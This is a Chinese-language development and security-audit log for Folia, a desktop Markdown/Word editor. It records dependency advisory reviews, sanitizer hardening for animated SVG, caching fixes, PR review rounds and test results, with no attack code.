- **依据：** GitHub reviewed 官方公告库快照 `2c4d7567`，本地读取 38,917 条 reviewed 公告（8,461 条 npm），同一 semver 算法匹配锁定 338 个版本、503 个相关依赖公告条目；无不能解析的锁版本或范围。基线 72 条版本匹配，其中生产 19（11 HIGH、3 MODERATE、5 LOW），开发 53（含 2 CRITICAL）。版本匹配不代表实际运行可利用。
- **范围：** 仅 DOMPurify 3.5.0、Mammoth 1.12.3、其 xmldom 0.8.15、docx 的 nanoid 5.1.16 与同时解析的开发 nanoid 3.3.20；其余锁版本不变。应用实际使用 Mammoth 转换不可信 DOCX 并以 DOMPurify 清洗；保留现有清洗选项，不增加权限、不引入依赖。
- [x] 同一公告库复核：72→51，19 条生产匹配及 2 条开发 HIGH 消除，无新增；仍有 51 条开发匹配（2 CRITICAL、21 HIGH、23 MODERATE、5 LOW）。开发 Vite 的 critical 条件为网络暴露开发服务器；本仓默认本机，测试显式回环。cross-spawn 的 critical 条件为 Windows batch 命令与不可信参数；另行验证开发工具兼容，不在生产补丁中扩大更新。
- [x] `npm ci --ignore-scripts` 成功（首次 registry ECONNRESET，标准限次重试成功）；新增真实合成 DOCX 通过 Folia Mammoth+DOMPurify 的正文、表格和标签字面量回归，最终 typecheck、严格 lint、Vitest 86 文件 / 1114 项、生产 build（最大 JS chunk 372.77 kB）、Rust 95 项与 cargo check 通过。临时隔离配置使用已有 Chromium 1255，文档完整性（含真实 DOCX 旧标签恢复）、布局、富媒体、资源错误矩阵、动态 SVG 共 148/148 通过；未实测原生 Windows/WebView，CI 待回执，未合并。

### 项目审计与优化（2026-12-29）

- **来源与状态** 用户要求审计并优化 Folia。本轮完成本地候选和后台验收，后续修订与交付见上方 PR 复核记录。用户可见变化见 [CHANGELOG](../CHANGELOG.md)，保存与恢复的取舍见 [DECISIONS](DECISIONS.md)。
- **工作树** 基于 v0.8.9 的 `b0559a7d4dd199197c98194913b232978a63da9d`。Codex 在 `folia-audit`（`fix/repo/document-integrity`）集成并独立验收。Bohr 在 `folia-tables`（`fix/repo/table-row-groups`）负责表格及 Rust 受管图片写入，Hubble 在 `folia-statuspath`（`fix/repo/status-path-preference`）补齐路径偏好，`folia-baseline` 同基准分离检出作对照。以上均为短期工作树，保留供复核，采用后按授权回收。原主目录及在途修改保留。
- [x] **复现与判别** 基线布局、资源、启动等 64 项中 20 项失败。按产品约定区分失效的旧断言和功能缺陷。复现空标题组合输入进入隐藏标记、切换前丢失最后输入、独立窗口覆盖草稿、源码跨标签撤销和 Shift 快捷键失效。
- [x] **修复与复审** 按标签核对保存回执与最新编辑，隔离窗口备份，失败时保留原窗口或可恢复副本。覆盖临时图片、重名、另存取消、保存期间继续输入和重新打开。补齐 Word 行组分页、状态栏路径偏好和文末大纲行为。首轮扩展回归 167/168，源码滚动恢复后跳至 1 px。隔离编辑器并等待稳定布局后，滚动和撤销专项连续两轮 8/8。
- [x] **主编辑器 mpath 外链边界（原 PR #226 独审后续）** 对 `href` 与 `xlink:href` 只允许文档内片段。清洗测试和 `e2e/wechat-animated-svg.spec.ts` 验证主 IR 中本地路径动画矩阵变化、源码往返及外链探针零请求。公众号白名单不增加 `mpath`。本次单独完成，未追溯计入 PR #226。
- [x] **性能对照** 在 Node 24 下对基线和候选的 `saveSession` 使用同一内存存储，按先后交替顺序预热 4 轮、采样 15 轮。12 份各 250,000 字符的已保存文档，整份 JSON 序列化从 10 次降至 2 次，耗时中位数 175.98 → 75.96 ms。3 份各 80,000 字符的文档从 2 次降至 1 次。两组写入结果均逐字相同。数据仅描述合成样本，不含磁盘和 WebView 开销。

| 验收阶段 | 结果与证据 |
|---|---|
| 构建、类型与静态检查 | Node 24.24.0，`npm run build`、`npm run typecheck`、`npm run lint -- --max-warnings=0`、`git diff --check` 通过。`npm ls --depth=0` 无缺项，105 个源码模块的静态运行时导入图未检出环。 |
| 自动化测试 | `npm test -- --maxWorkers=2` 通过 85 个文件、1,054 项。Rust 在 `src-tauri` 下 `cargo test --offline --locked -j 2` 通过 93 项，`cargo clippy --offline --locked --all-targets` 通过。 |
| 开发入口 | 隔离回环服务与无头 Chromium，排除接触系统剪贴板的 6 项后通过 172/172。`e2e/document-integrity.spec.ts` 新增 20 项并纳入 CI，覆盖多页共享存储、模拟桌面调用、实际编辑器及解包检查 DOCX 正文。 |
| 生产入口 | Vite preview 的文档完整性、会话恢复、SVG、滚动和 #211 专项 52/52。另用页内剪贴板替身与合成复制事件复测 6/6，检查下载产物。开发和生产用例有重叠。 |
| macOS WebKit | 无窗口、非持久化 WKWebView 加载生产资源，验证路径显示、切标签撤销、287,009 个 UTF-16 码元的草稿保存及重载、所见即所得标题。没有激活应用或附加可见窗口，未接入真实 Tauri 桥。 |
| 交付边界 | `NOT_VERIFIED` 打包应用原生对话框、真实跨窗口拖放和退出、系统剪贴板、Windows WebView2 与微软拼音、远端 CI。此处的浏览器回归不替代上述验收。 |

**剩余边界** 所见即所得编辑器的跨标签撤销仍待 ISS-231 评估。单窗口内按目标路径排队，跨进程并发仍需另验。超过会话总预算时不能保证最新大草稿完整恢复。未落盘图片的字节只在原窗口内，崩溃后需重新插入，已落盘图片在正文写入失败后可能保留。正文写入中断风险已单列待处理。

### 本地媒体异步回写与资源预算（2026-12-29 安全审计续）

- **实证：** 合成延迟 IPC 回归在基线复现：旧文档图片落入当前复用 DOM、待解析期间改动 src 被覆盖、12 个不同资源同时原生读取、第二次解析破坏 data-URL srcset。既有成功缓存仅按 500 条计数，没有字符串体积上限。
- **范围：** 最新容器/属性标记和原值复查后才回写；保留同路径 in-flight 去重与 30s 失败缓存，限制四路原生读取，成功缓存新增 128 MiB 保守字符串体积预算与 500 条上限，按最近访问逐出；srcset 按 data-URL token 正确分隔、无改变原样返回。未改变 Rust 路径/权限检查、DOM 中实际载荷或源文档内容，不宣称总 WebView 内存封顶、旧资源在磁盘替换后即时失效。
- [x] 四项基线红转绿、追加六项兼容回归（缓存预算/计数、混合 srcset、所有媒体属性过时回写、无路径、失败 slot 释放）；最终 Vitest 86 文件 / 1123 项、typecheck、严格 lint、生产 build（最大 JS chunk 372.77 kB）、Rust 95 项与 cargo check 均通过。
- [x] Chromium 临时隔离配置（已有 1255）：布局、预览资源、资源错误矩阵、富媒体跨面板与夹具共 75/75 通过。未实测原生 WebView 的内存曲线或 Windows 实机；CI 待回执，未合并。

### 动态 SVG 的公众号预览与导出（PR #226，2026-10-30）

- **来源与范围：** 用户要求检查文稿中的动态 SVG，确认后授权公众号 HTML 预览、复制与导出适配，以及提交、PR、独立 review 和合并。主会话是当前 `svg-motion-audit` 工作树的 writer；Word/DOCX 不增加专门适配，不发布新版本。
- [x] 复现透明度动画被过滤导致图示空白，建立公共合成 fixture。
- [x] 提交首轮候选并创建 Draft PR #226，首轮三项 CI 通过。
- [x] 完成独立首审，结论 `REQUEST_CHANGES`。
- [x] 修复动画值的外部资源引用、危险引用被剥除后的目标变化，以及 `keyPoints` 丢失。
- [x] 补回归、接入 CI 的动画用例并验证本地候选。
- [x] 同一 reviewer 对返修候选复审通过，关闭首轮三项 finding。
- **首审记录：** head `8a19c2b723cc1a2af790a7cf968799f9e552e962`。P1：`set`/`animate` 可通过 `filter` 等目标的动画值发起外部 SVG 请求；P2：公众号白名单丢失 `keyPoints`，路径中点从 20 变成 50；P2：DOMPurify 先清除危险 `href`，剩余动画可能改为作用于父节点。三项需修复后重新验收。
- **已有证据与边界：** 首轮 CI run `40924583626` 的前端、Chromium 和 Rust 三项通过，但当时 Chromium job 未纳入新增动画用例；本地新增用例通过。真实文稿在 Folia 的 Chromium 预览中保留 34 个 `animate`、7 个 `animateTransform` 并播放。此前两条 `illegal-mermaid` 用例在基线同样失败；macOS WKWebView、Windows WebView2 和公众号平台粘贴后的二次清洗仍未验，不把 Folia HTML 产物通过称为平台验收通过。
- **返修验收：** 改用独立 DOMPurify 实例的元素钩子，在属性被剥除前拒绝危险节点；绘图目标白名单和资源值逐项检查覆盖 `set`/`animate`、单值/多值及命名空间引用。补齐 `keyPoints`，新增动画文件加入 CI 的显式清单。严格 lint、typecheck、build、全量 Vitest 85 文件 / 1010 项通过；两个服务的 73 项单测通过。生产 `vite preview` 上动画 3 项与 Mermaid 保真 3 项共 6/6 通过，实际读取复制完成后的原始 HTML 剪贴板和下载文件，路径中点均为 20，危险动画无外部请求。首次生产探针的剪贴板读取早于异步写入终态，保留其 `InvalidStateError` 失败记录；用例改为等待复制成功并读取原始 HTML 后通过，未放宽动画断言。
- **独立复审：** 原生 `code-reviewer`（Ohm）对代码候选 `875873bedc67a05a31d56d2ed06bbc949a398a64` 给出 `APPROVE`；独立重跑三个首审探针及生产六项 E2E，确认外部请求为 0、路径中点为 20、危险引用不再隐式转嫁父节点；并核全量 1010 项测试通过。未以作者自审或 GitHub 自 approve 代替独审。
- **集成交付：** 用户已明确授权合并；[PR #226](https://github.com/cat-xierluo/Folia/pull/226) 是唯一集成入口，最终 head 的 checks、`MERGED`、`mergedAt` 和合并 OID 以该 PR 服务端回执为权威，不在多个文档复制维护。复审后的收口提交仅补任务状态和 P3 登记，代码候选保持不变；本机主目录、已安装应用与版本发布分别结算。


- **2026-08-16** ISS-194 PR #131 独立 review 回合（首轮 REQUEST_CHANGES → 修复后复审 APPROVE）：**M-1 已修**——CRLF 文档 `split('\n')` 残留 `\r` 让 `FENCE_CLOSE_PATTERN` 永不命中，首个围栏后整篇被当代码块、图片全部不归一化（node 实测复现）；修复为剥离 `\r` 参与判定、输出原样回接（换行风格逐字节保留），+4 项 CRLF 守卫测试，单文件 25/25、全量 749/749、lint/build 0 error。**M-2 复现成立但降级 MINOR 不改**——作者首轮复跑被 shell 转义吃掉反斜杠、误判为「不复现」（已勘正）；字符码构造（零转义歧义）复测确认：目标含未转义空格且 title 含 `\"` 后跟 `)` 的构造，归一化时 title 被并入目标编码。但该输入本身即非法 CommonMark（目标含未转义空格，归一化前后都不渲染为图片，无渲染回归），三个合法 title 转义变体实测全部正确；reviewer 复审主动降级 MINOR。**m-1（HTML 属性内字面文本被归一化）、M-2、`\r\r\n` 双 CR 行尾（无现实工具产出）登记进 DEC-140 已知边界**；m-2~m-5、n-1~n-7 为次要 / 已登记边界 / 验证性确认，不改。复审核实：M-1 逐字节实测 + 6 项回归探针全过。issue #130 / PR #131。
- **2026-08-16** 完成 ISS-194（L1 直接修复，用户会话报告）：修复转录工具生成的「目标含空格」Markdown 图片不渲染。根因：CommonMark 禁止非 `<>` 包裹的行内图片目标含空格，Lute 严格遵循、整段按普通文本输出（用户文档 94 张幻灯片归一化前 `<img>` 渲染数为 0），`localImageResolver` 无 `<img>` 可处理。修法：新增 `markdownImagePathNormalizer`（未转义空格/Tab → %20/%09，围栏与行内代码逐字节保留、幂等）接入 `fileService.openPath` markdown 分支（三条读盘路径唯一收口），`content`/`lastSavedContent` 同步归一化不误标 dirty。验证：新增 24 项单测（21 归一化 = 17 主用例 + 4 项回归守卫 + 2 fileService + 1 解析链路守卫）；`npm test` 745/745、typecheck / lint 0 error、`npm run build` 0 error；用户原文件 node + vendored Lute 端到端 94/94 渲染为 `<img>`。真机 WKWebView 显示移交用户确认。详见 CHANGELOG [Unreleased] / DEC-140。
- **2026-08-14** v0.7.0 NOT_VERIFIED Web 层收口（用户会话直接指派）：新增转正回归 `e2e/theme-ui-visual-guards.spec.ts` 4 项——①6 套内置主题卡真实渲染（`getComputedStyle` 断言 className→CSS 生效，防「Wave 2-B 写 className 不写 CSS、711 单测全绿漏过」类回归）+ 逐套切换断言根 div CSS 变量注入与 isDark 映射 + 古典 elementCss；②主题选择 reload 保留；③自定义 CSS 导入全链路（槽位计数、sanitize 剥 `@import` 留正常规则、elementCss 注入、license 锁定行）；④代码块复制按钮（hover `is-visible` 淡入、overlay 不进 IR DOM、`is-copied` 反馈、chromium 真实剪贴板断言）。同步把 CHANGELOG [0.7.0] 主题系统 / 代码块复制两条的 NOT_VERIFIED 口径收窄（真机剩余仅 WKWebView 观感 / 剪贴板）。验证：新 spec 4/4 + 既有 `theme-system-guards.spec.ts` 2/2 + lint/typecheck 0 error。ISS-192（osascript 系统注册）/ ISS-188/189（fileWatchService）仍真机项不变。
- **2026-08-14** 核实清理「待处理」区：经代码核实，ISS-133（`StatusBar.tsx:109` 双击复制）、ISS-134（被 ISS-180/185 解决）、ISS-135（`app.css:3597` 改 grid 对齐）、ISS-136（`EditorPane.tsx` useMemo 驱动字体重算，实时观感待真机）、ISS-137（`ShortcutsSection.tsx` 已删，统一 hover 提示视为可选增强）、ISS-138（`RecentFilesPage.tsx` 已存在）均已落地，ISS-132（v0.3.18 源码模式白屏发布回归）/ISS-139/140 早已完成；ISS-087 按用户决定撤销（长期内测码方式，不商业化）。上述条目从「待处理」移入归档。CHANGELOG 未单独标注这些 ISS 编号，实际改动散落在 PR #85/#95 等提交中。
- **2026-06-05** 完成 ISS-139：补 `CONTRIBUTING.md`（约 170 行）+ `.github/PULL_REQUEST_TEMPLATE.md` + README "贡献" 段链入。规则按"必读文档 / 必跑验证 / PR 流程 / 明确禁止项（破坏核心功能 / 危险桌面行为 / 回退项目决策 / 污染主分支）/ AI Agent 专项 / 失败阻塞 / 行为准则"七块组织，明确禁止 `Mod-z` 等核心快捷键被禁、`prevent_close + hide` 关不掉窗口、外部 localhost webview、删减 license 校验、"Not run in this step" 等红线。提交 `b15a623 docs: add contributing guide and PR template`，4 文件 / 322 行新增。
- **2026-06-05** 新增 ISS-133 ~ ISS-137 与 ISS-138 草稿：整理用户最新一轮桌面复验反馈。ISS-133 状态栏路径双击复制（`StatusBar` 增加 `onDoubleClick` + 剪贴板写入 + 轻量反馈）；ISS-134 设置页首次打开仍闪烁的回归排查（沿 ISS-130 思路继续确认 overlay 入场动画 / `useSettings` 抖动 / 通用分区预热）；ISS-135 关于页作者区与项目信息区基线对齐；ISS-136 阅读字体调整后预览不实时更新，改为 CSS 变量 + 主动刷新通道；ISS-137 移除设置页独立“快捷键”分区，把快捷键收敛到 `shortcutRegistry` + 功能入口 `<ShortcutHint>` hover / focus 提示；ISS-138 空状态展示“最近打开的文件”列表（参考 PDF Expert 风格，含清空入口），状态为"待用户确认"，等拍板后再排期实现。
- **2026-06-04** 完成 ISS-132：修复最新发布包主页面空白风险。根因分两层处理：Vite 生产产物改为 `base: './'`，让 Tauri 嵌入式 WebView 稳定加载 `./assets/...`；CodeMirror 继续按明确包边界拆分，避免 `editor-vendor` 被 `maxSize` 任意切分后在源码模式触发 `Class extends value undefined` 并清空 React 根节点。验证：`npm test -- src/build/viteConfig.test.ts` 先失败后通过；`npm run build` 后 `dist/index.html` 使用相对资源路径；生产预览点击“源码模式”后 `.app-layout`、`.app-toolbar`、`.cm-editor` 均存在且无 page error；`npm run tauri:build:local` 成功生成 `.app` 和 `.dmg`；`npm test`、`npm run lint`、`npm run test:e2e`、`git diff --check` 通过。
- **2026-06-01** 完成 ISS-131：重做 Markdown 阅读字体设置模型，Settings / 预览改为“中文字体 / 英文字体 / 标题字体”三组选择，默认均为普通“默认”入口，并支持自定义字体名；旧版 `Chinese Optimized`、`Chinese Serif`、`Iowan Old Style`、`Georgia` 等预设按语义迁移到新字段。Markdown 阅读预览、`.docx` HTML 预览和 Vditor 即时渲染编辑共用新字体栈；H1-H6 默认跟随正文或统一标题字体，不再按层级混用衬线/非衬线。验证：`npm test -- src/services/settingsService.test.ts src/components/settings/PreviewSection.test.tsx`、`npm run typecheck`、`npm run test:e2e -- --grep "preview font settings"`、`npm test`、`npm run lint`、`npm run build`、`git diff --check` 通过；本地浏览器打开 `http://127.0.0.1:5173/` 复验设置页三组字体选择和阅读字体变量更新正常。
- **2026-06-01** 完成 ISS-130：复查多版本后仍存在的源码模式异常和设置页首次打开长加载。根因定位为生产构建中 `editor-vendor` 按 `maxSize` 被任意拆分，CodeMirror 首次加载时报 `Class extends value undefined` 并导致源码编辑器挂载失败；设置页外壳仍作为懒加载组件，早点击时会先展示加载骨架。修复为按明确包边界拆分 CodeMirror 相关依赖、设置页轻量外壳改为同步可用、源码编辑器增加入口/空闲预加载，并补构建配置和设置首开回归测试。验证：`npm test -- src/app/AppLayout.test.tsx src/build/viteConfig.test.ts src/app/AppLayoutSourceEditor.test.tsx`、`npm run typecheck`、`npm run build`、生产预览 Playwright 复验、`npm test`、`npm run lint`、`git diff --check`、`npm run test:e2e -- e2e/preview-resources.spec.ts`、`npm run test:e2e -- --grep "source mode|source edits|settings modal"` 均通过。
- **2026-06-01** 新增 ISS-131：调研 Obsidian、Typora、MarkText、Bear、iA Writer、Ulysses、Zettlr、VS Code Markdown Preview 与 Tableau 的字体设置模式。结论：Markdown 工具主流是按“界面 / 正文阅读 / 等宽代码 / 标题”这类角色拆分，Tableau 也是按 workbook、worksheet、title、header、tooltip 等区域拆分，不是按中文/英文语言拆分；但 Folia 面向中文法律文档且已有 Word 导出 eastAsia/ascii 经验，可在阅读设置中提供中文字体和西文字体两个选择框，同时默认保持一个普通、克制的“默认”入口，并修复 H1/H2 衬线、H3/H4 非衬线导致的层级割裂。
- **2026-06-01** 完成 ISS-127 / ISS-128 / ISS-129：补齐桌面文件关联和系统双击打开事件链路，前端启动时优先处理系统传入文件再恢复上次文件；`.html` 文件改为提取正文后安全直读预览，保留 `align`、`text-align`、`white-space` 等阅读排版语义；稳定 HTML 阅读页切换“编辑源码”新增真实 CodeMirror 渲染回归保护。验证：`npm test -- src/services/htmlReadingPreviewService.test.ts src/services/tauriCapabilities.test.ts src/app/AppLayout.test.tsx src/app/AppLayoutSourceEditor.test.tsx`、`cd src-tauri && cargo check`、`npm run typecheck`、`npm test`、`npm run lint`、`npm run build`、`npm run tauri:build:local` 均通过；打包后的 `Folia.app/Contents/Info.plist` 已包含 Markdown / HTML / Word 文档关联；并打开本地 Vite 页面确认主界面正常加载。
- **2026-05-30** 完成 ISS-126：设置页改为分区级懒加载，默认“通用”首屏不再静态解析 Word 导出、HTML 导出、授权和关于页；新增设置页加载边界回归测试。验证：`npm run typecheck`、`npm test`、`npm run build` 通过；生产构建中 `SettingsPage` chunk 从约 34KB 降到约 10KB，首次动态导入不再关联 `wechatPreviewService`、DOMPurify 和 `wordPreviewStyle`。
- **2026-05-29** 新增 ISS-126：记录软件启动后首次打开设置页仍可能卡顿的问题。初步根因定位为 SettingsPage 当前只做整页懒加载，默认“通用”首屏仍会随整页 chunk 一起解析 Word 导出、HTML 导出、授权、关于等低频分区；生产构建中 SettingsPage 动态 import 关联 `SettingsPage`、`ui-vendor`、`wechatPreviewService`、`purify.es`、`wordPreviewStyle` 等 chunks。同步清理 TASKS 正文：已完成任务不再占用“待处理”正文，完成内容由本进度日志和 `CHANGELOG.md` 发布说明归档。
- **2026-05-29** 准备发布 v0.3.12：版本号统一到 `0.3.12`，`CHANGELOG.md` 拆分 `0.3.12` / `0.3.11` 发布说明，并记录本次中文字体、构建拆包和 DOCX XML 回归修复。验证：`git diff --check`、`npm run typecheck`、`npm test`、`npm run lint`、`npm run build`、`cd src-tauri && cargo check` 均通过。
- **2026-05-29** 发布 v0.3.12：推送 `main` 与 annotated tag `v0.3.12`，GitHub Actions Release run `26626281208` 构建 macOS aarch64 / macOS x86_64 / Windows 三平台产物并发布 GitHub Release；首次运行在 Gitee 同步阶段失败，重跑 failed job 后成功。GitHub Release 地址：https://github.com/cat-xierluo/Folia/releases/tag/v0.3.12
- **2026-05-29** 完成 ISS-124：Markdown 阅读和 Vditor 即时渲染编辑默认改用中文优化字体栈，设置页新增“中文优化 / 系统默认 / 中文宋体 / Iowan Old Style / Georgia”预设，并对旧默认 `Iowan Old Style` 做一次性迁移；同步更新 `docs/DESIGN.md`、`CHANGELOG.md` 和设置服务回归测试。验证：`npm run typecheck`、`npm test`、`npm run lint`、`npm run build`、`git diff --check` 均通过。
- **2026-05-29** 完成 ISS-121 / ISS-060：生产构建增加 Rolldown 依赖拆包组，主入口和重型编辑 / 导出依赖拆分到独立 vendor chunks，`npm run build` 不再出现 chunk size warning；新增 `.docx` XML 结构回归测试，直接检查 HTML 表格导出后的 `gridSpan`、`vMerge`、表头行和表格行数量，并修复 HTML 表格正文行输出 `tblHeader=false` 节点的问题。验证：`npm run typecheck`、`npm test`、`npm run lint`、`npm run build`、`git diff --check` 均通过。
- **2026-05-22** 完成 ISS-113：根目录配置文件整理。ESLint、Playwright、Vite 和 TypeScript 配置集中迁移到 `config/`，日常命令通过 npm scripts 指向新配置路径，根目录只保留包管理文件、前端入口、桌面工程入口、文档和源码目录。验证：`npm test`、`npm run typecheck`、`npm run lint`、`npm run test:e2e -- --grep "settings modal"`、`npm run build`、`git diff --check` 均通过。
- **2026-05-22** 完成 ISS-110 / ISS-111 / ISS-112：自动更新发现新版本后改为后台静默下载，不再显示阻塞式更新弹窗；下载完成后在顶部工具栏显示“重启更新”，点击后安装并重启。导出设置页继续减法，移除 Word / HTML 自定义槽位顶部重复导入按钮，收窄设置页预览和放大层，授权页不再展示购买、订阅或收费流程说明，并新增日文界面选项。Word `.docx` 表格导出补齐预设 `row_height` 与 `cell_margin`，让表格行高和单元格边距与纸张预览映射一致。验证：`npm test -- src/services/settingsService.test.ts src/services/word/table-handler.test.ts src/services/wordPreviewStyle.test.ts src/services/updateService.test.ts`、`npx tsc --noEmit`、`npm run lint`、`npx playwright test e2e/layout-behavior.spec.ts --grep "HTML export settings|Word export settings|license settings|Japanese|settings modal"`、`npm run build`、`git diff --check` 均通过。
- **2026-05-21** 完成 ISS-109：HTML 导出自定义槽位移除设置页内手写 CSS 表单和粘贴导入区，改为导入 `.css` 样式文件或 `.json` 预设文件；Word / HTML 设置页预览侧只显示预设名，示例页说明压缩为“选中文本即可复制”。关于页图标与微信二维码确认通过本地资源打包，生产构建产物包含 `folia-icon` 与 `wechat-qr` 图片。验证：`npm test -- src/services/wechatPreviewService.test.ts src/services/wordPreviewStyle.test.ts src/services/word/parser.test.ts src/services/word/formatter.test.ts src/services/word/table-handler.test.ts`、`npx tsc --noEmit`、`npm run lint`、`npx playwright test e2e/layout-behavior.spec.ts --grep "HTML export settings|Word export settings|settings modal"`、`npm run build`、`git diff --check` 均通过。
- **2026-05-21** 完成 ISS-108：README 补充普通用户下载入口、macOS 首次运行 quarantine 处理命令、开发 / 验证 / 构建说明，并参考 Legal Skills 项目完善作者介绍；复验后移除发布流程和 Tauri updater 内部说明。
- **2026-05-21** 完成 ISS-106 / ISS-107：设置页首次打开改为预加载 + 完整 modal 骨架 fallback，并补轻量进入动效，避免只先变暗；Word / JSON 示例页和 HTML / CSS 示例页精简为只展示可选中示例文本，相关复制/导入/导出按钮回收到自定义槽位页。Word 导出修正首行缩进、列表/引用/代码块缩进、行内代码颜色和图片宽度约束，Word 纸张预览补齐列表、引用、代码块、行内代码、分割线、表格行高等样式映射。验证：`npm test -- src/services/wordPreviewStyle.test.ts src/services/word/parser.test.ts src/services/word/formatter.test.ts src/services/word/table-handler.test.ts`、`npx tsc --noEmit`、`npm run lint`、`npx playwright test e2e/layout-behavior.spec.ts --grep "HTML export settings|Word export settings|settings modal"`、`npm run build`、`git diff --check` 均通过。
- **2026-05-21** 完成 ISS-095 ~ ISS-100：将“公众号导出”提升为与 Word 导出并列的“HTML 导出”体系；设置导航、工具栏和右侧面板改为 HTML 导出 / HTML 预览语义，保留“复制到公众号编辑器”动作。新增 3 套简单通用内置 HTML 主题、2 个常规自定义 CSS 槽位、CSS 示例、CSS 预设文件导入 / JSON 交换、旧 `wechatCustomCss` 自动迁移和相关单元 / 组件 / E2E 回归。
- **2026-05-21** 完成 ISS-101：统一 Word / HTML 导出设置页的二级页布局和预览策略；Word 纸张预览只在预设库显示，HTML 文章预览只在预设库和自定义槽位显示；HTML 内置预设收敛为 3 套简单通用主题，自定义槽位主路径改为 CSS 预设语义。验证：`npm test -- src/services/wechatPreviewService.test.ts src/services/settingsService.test.ts src/components/WechatPreviewPane.test.tsx`、`npm run lint`、`npx tsc --noEmit`、`npm run build`、`npx playwright test e2e/layout-behavior.spec.ts --grep "HTML export settings|Word export settings"`、`git diff --check` 均通过。
- **2026-05-21** 完成 ISS-103：Settings 新增“授权”页面，Word / HTML 自定义槽位页的锁定槽位可跳转输入内测码；`licenseService` 负责本地内测码验证和授权缓存；授权启用后 Word / HTML 自定义槽位上限从 2 提升到 8。可见文案统一为“内测授权 / 内测码”。
- **2026-05-21** 完成 ISS-104：主 Markdown 显示区域继续压缩上下留白，WYSIWYG / Live Preview 顶底 padding 降至 10px，普通预览和稳定 HTML table 预览同步收紧，Floating TOC 起点上移且长 TOC 可在状态栏上方内部滚动；Playwright 布局回归已收紧到 8px ~ 12px 阈值。
- **2026-05-20** 完成 ISS-090 ~ ISS-094 并通过规格/质量审查：新增第一阶段公众号复制右侧互斥面板，复用 Vditor 渲染与 `wechatPreviewService` 统一生成预览、剪贴板 HTML、纯文本和 warnings；复制优先写入富文本 `text/html` 与纯文本 fallback，导出 HTML 支持 Tauri 保存和浏览器 Blob 下载；复制/导出正文节点已内联主要文章样式和安全作用域下的可解析自定义 CSS。该阶段的 `wechatCustomCss` 后续已迁移进 HTML 导出预设体系。验证：`npm test`、`npm run lint`、`npx tsc --noEmit`、`npm run build`、`npx playwright test e2e/layout-behavior.spec.ts`、`git diff --check` 均通过。
- **2026-05-20** 完成桌面复验后续优化：关于页移除 Folia 标题下能力说明和作者方向；主编辑/阅读区继续压缩上下留白；Floating TOC 展开面板改为半透明并修复未固定时轨道到面板的 hover 断层，条目现在可点击；普通 Markdown 默认改用 Vditor `ir` 即时渲染模式，当前编辑块显示 Markdown 标记，离开后恢复预览观感。验证：`npx tsc --noEmit`、`npm test`、`npx playwright test e2e/layout-behavior.spec.ts`、`npm run build` 通过；`npm run tauri -- build` 已生成 `.app` / `.dmg`，但 updater 包签名因本机缺少 `TAURI_SIGNING_PRIVATE_KEY` 失败。
- **2026-05-20** 新增桌面复验后续优化项：关于页去掉 Folia 下方能力说明和作者方向；主编辑/阅读区参考 Typora Live Preview 的连续写作面思路继续压缩上下 padding，减少底部空白限制；Floating TOC 展开面板增加透明度，并修复未固定时从左侧轨道移动到面板会因 hover 断层而消失、导致无法点击条目的交互 bug；普通 Markdown 编辑从 Vditor `wysiwyg` 切到更接近 Obsidian Live Preview 的 Vditor `ir` 即时渲染模式，使当前编辑块显示 Markdown 标记，离开后恢复预览观感。
- **2026-05-20** 完成 ISS-083 / ISS-084 / ISS-085 / ISS-088 / ISS-089：Floating TOC 固定逻辑统一到左侧刻度轨道并按标题层级区分刻度；Word 导出设置拆成 `预设库 / 自定义槽位 / JSON 示例` 二级页且共享右侧纸张预览；关于作者区改为左右两栏、移除微信号文字和作者业务方向；HTML table 文档默认稳定阅读但提供显式“编辑源码”入口，普通 Markdown WYSIWYG 可编辑；收紧编辑/预览上下留白改善大文档可视区域。验证：`npx tsc --noEmit`、`npm test`、`npx playwright test e2e/layout-behavior.spec.ts`、`npm run build` 均通过。
- **2026-05-20** 记录桌面复验未修复项：ISS-083 / ISS-084 / ISS-085 明确为仍待处理，分别覆盖 TOC 固定逻辑与层级刻度、Word 导出设置二级页面、关于作者二维码/微信号关系；新增 ISS-088 记录 HTML Markdown 与普通 Markdown 编辑能力回归，新增 ISS-089 记录大文档可视区域和上下留白过大问题。当前仅记录，不改实现。
- **2026-05-20** 完成 ISS-079：设置页导出语义改为“Word 导出”；预设纸张支持点击放大查看，`Esc` 优先关闭放大层；自动检查更新恢复为默认开启但可关闭的简洁开关，并修复延迟期关闭再开启不会重新排期检查的问题；快捷键页移除命令面板占位，只保留打开、保存、另存为和导出 Word。验证：`npx tsc --noEmit`、`npm test`、`npx playwright test e2e/layout-behavior.spec.ts`、`npm run build` 和 Tauri 本地打包均通过。
- **2026-05-20** 完成 ISS-082：排查标题栏拖动在打包 App 中仍失效的问题。根因收敛为 Tauri v2 capability 未显式授权 `startDragging()` / `toggleMaximize()`，同时前端 fallback 对 `MouseEvent.buttons === 1` 过度依赖且根标题栏保留了 Electron 风格 `-webkit-app-region`。已补授权、放宽左键判断、移除 CSS 抢事件风险，并新增 capability 与 `buttons = 0` 回归测试。
- **2026-05-20** 更新 ISS-086 / ISS-087：按用户最新口径取消商业版本表达。常规版本固定 2 个自定义 Word 导出预设槽位，内测授权用户可通过内测码使用更多槽位；该能力定位为内测功能授权，不作为公开售卖或经济行为。代码文案已从 Pro / 免费槽位改为常规槽位 / 内测授权，并通过 `npx tsc --noEmit`、`npm test -- settingsService`、`npm run build`。
- **2026-05-20** 新增 ISS-083 ~ ISS-086：记录下一批设置与授权体验优化。Floating TOC 固定逻辑统一到左侧横线轨道；Word 导出设置改为二级页面；关于作者区改为左右两栏并移除微信号文字；高级槽位优先采用内测激活码入口和可替换授权服务，暂不在桌面端内置支付密钥。
- **2026-05-20** 完成 ISS-080：关于页去掉法律/财税等行业限定，改为面向知识工作者的 Markdown 阅读与 Word 导出工具；版本、更新和项目地址集中到应用信息区；作者区移除个人介绍，新增 GitHub 主页、微信号和微信二维码；二维码保存为 `docs/wechat-qr.png` 并同步到 README。
- **2026-05-20** 完成 ISS-081：Word 导出设置页新增自定义预设槽位可视化。内置预设和自定义槽位分组展示；常规版本固定显示 2 个空槽位，空槽位可触发导入 JSON；内测授权槽位以锁定提示展示；历史超限自定义预设继续可见并标记为历史兼容。
